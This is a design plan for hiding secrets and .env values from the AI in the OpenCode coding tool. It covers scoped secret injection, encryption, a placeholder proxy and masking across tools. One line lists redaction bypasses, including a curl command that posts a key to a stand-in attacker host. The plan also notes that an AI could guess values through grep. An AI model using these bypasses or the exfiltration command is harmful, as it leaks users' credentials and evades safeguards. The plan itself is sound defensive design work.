# Secret sharing and hidden `.env` values

Status: plan only. Nothing here is implemented yet.

## Goal

1. You can give the AI a secret to use, such as an API key, without the AI seeing its value.
2. When the AI reads a `.env` file, it sees the variable names but not the values.

## What already exists

OpenCode has an experimental secret store, off by default in every build. Turn it on with `OPENCODE_FLAGS=env_secrets`
or `experimental.env_secrets: true`.

| Part | Where | What it does |
| --- | --- | --- |
| Store | `packages/core/src/env-secret.ts` | Saves global and project secrets. The API never returns values. |
| Request tool | `packages/core/src/tool/plugin/env-secret.ts` | `request_secret` asks you for a named secret in a masked prompt. |
| Shell injection | same file, `create.before` hook | Adds every stored secret to every shell command's environment. |
| Redaction | `packages/core/src/env-secret/redact.ts` | Replaces stored values in tool results with `[REDACTED:NAME]`, including base64, URL and JSON forms. |
| Prompt text | `packages/core/src/env-secret/instructions.ts` | Tells the AI which names exist. |
| Desktop UI | `packages/desktop/features/settings/src/pages/secrets.rs` and the inline secret card | Adds and removes secrets. |

This plan extends that store. It does not add a second one.

## What is missing

- **Every command gets every secret.** `ls` receives your production key as well.
- **Redaction can be bypassed.** `echo $KEY | rev`, printing a key in pieces, or `curl https://evil.example -d "$KEY"`
  all get past text matching. Values under 6 characters are never matched.
- **Values are stored as plain text** in the OpenCode SQLite database.
- **`.env` files are not hidden.** The default rule asks before reading `*.env`. Once you approve, the AI and its model
  provider get the full contents.
- **External agents are not covered.** Claude Code, Antigravity, Cursor, Kiro and Junie read files and run commands
  with their own tools. OpenCode tools they call through the harness plugin skip the `execute.after` hook, so they skip
  redaction too.

## Part 1: use a secret without seeing it

### Phase 1: only give a command the secrets it needs

- Add an optional `secrets: string[]` input to the shell tool, listing names only.
- Inject only those names, replacing today's inject-everything behaviour.
- Ask for permission with action `secret` and the secret's name as the resource. Show the full command, because the
  command decides where the value goes.
- "Always allow" should cover one secret with one command pattern, never a secret with every command.
- If a command uses `$NAME` for a stored secret it did not list, return an error naming it.

### Phase 2: protect stored values

- Encrypt values at rest, with the key in the system keychain where there is one.
- Decide what happens on servers without a keychain (see open questions).
- Migrate existing plain-text rows, then clear the old values from the database and its write-ahead log.

### Phase 3: values the command never receives

Phases 1 and 2 still hand the real value to the command. A command you approve can leak it. To close that gap:

- Give the command a placeholder instead of the real value.
- Send its HTTPS requests through a local proxy that swaps the placeholder for the real value.
- Swap it only for hosts you approved for that secret, such as `api.stripe.com`.

This is the only phase that really means "use without seeing". It is also the hardest: it needs a local certificate the
command trusts, and it does not work for databases, SSH or tools that pin certificates. Those keep using phase 1.

## Part 2: hide values when reading `.env` files

### What the AI should see

File:

```dotenv
# Payments
STRIPE_KEY=sk_live_abc123
PORT=3000
EMPTY=
```

AI:

```dotenv
# Payments
STRIPE_KEY=[HIDDEN]
PORT=[HIDDEN]
EMPTY=
```

- Keep names, comments, blank lines, order and line numbers. Hide every non-empty value.
- Handle `export NAME=`, quotes, multi-line quoted values and trailing comments.
- If a line can't be parsed, hide the whole line. Never fall back to showing it.
- Hide values inside comments that look like `NAME=value`, which are often old keys.
- Apply it to `.env` and `.env.*`. Leave `.env.example` readable, matching today's permission rule.

### Where it has to apply

Changing only the read tool is not enough, because the AI has other ways to read the same file.

| Path | Plan |
| --- | --- |
| `read` tool (`tool/plugin/read.ts`) | Mask after the permission check and before the text is split into pages, so a value can't straddle two pages. |
| `grep` | Mask matches from these files. Otherwise the AI can guess a value by searching for it. |
| Code Mode `Bun.file` (`codemode/bun.ts`) | Mask in the same shared helper. |
| Shell, such as `cat .env` | Add the project's `.env` values to the redactor. This is best effort, like today's redaction. |
| `edit`, `write` and `patch` | See below. |
| Attached files, diffs and snapshots | Find where they enter the conversation and use the same helper. Not investigated yet. |
| External agents | Can't be enforced from OpenCode. Say so in the UI. |

Put the masking in one helper, for example `packages/core/src/env-secret/dotenv.ts`, so the rules can't drift apart.

### Editing a file the AI can't fully see

- Refuse any edit that would write `[HIDDEN]` into a file. Otherwise the AI could overwrite a real key with it.
- Let the AI add, rename or remove a variable by name.
- Mask old and new values in the diff the tool returns.
- To set a secret value, the AI calls `request_secret` and you type it. Writing it into `.env` needs a new option.

### Adding `.env` values to the redactor

Only add values that look secret: at least 8 characters, and either a name containing `KEY`, `TOKEN`, `SECRET`,
`PASSWORD` or similar, or a random-looking value. Adding `true`, `3000` or `production` would corrupt normal output.

## What this will not protect against

- A command you approve that sends the secret somewhere, until phase 3.
- Someone who already controls your user account.
- Secrets already in past conversations or already sent to a provider. Rotate those.

The UI should say "hidden from the AI", not "secure".

## Order of work

Each step is its own PR, behind the existing `env_secrets` flag:

1. `.env` masking helper, used by `read`, `grep` and Code Mode, plus the edit guard.
2. `.env` values in the redactor, covering shell output.
3. Per-command secrets and the permission prompt.
4. Redaction for OpenCode tools called by external agents.
5. Encryption at rest.
6. The placeholder proxy, starting with a short design of its own.

Step 1 comes first because it closes the most common leak and is small.

## Tests

- `.env` parsing: quotes, multi-line values, `export`, CRLF line endings, malformed lines, commented-out keys.
- No value from a fixture file appears in the output of any tool in the table above, including across page boundaries.
- Editing one variable leaves every other byte of the file unchanged, and writing `[HIDDEN]` is refused.
- A command gets only the secrets it listed, and a refused prompt runs nothing.
- `.env.example` and ordinary files are unchanged.

## Open questions

1. Should `.env` masking be on by default? Recommended: yes, once step 1 has been tested.
2. Should there be a "show this value to the AI" button? Recommended: per value, never for the whole file.
3. Which other files should be masked? Candidates: `.npmrc`, `.netrc`, `credentials.json`, `*.pem`.
4. On a server without a keychain, should OpenCode use a key file, ask for a passphrase, or refuse to store secrets?
5. Should harmless values such as `PORT` stay visible? Recommended: hide everything first, because guessing wrong leaks.
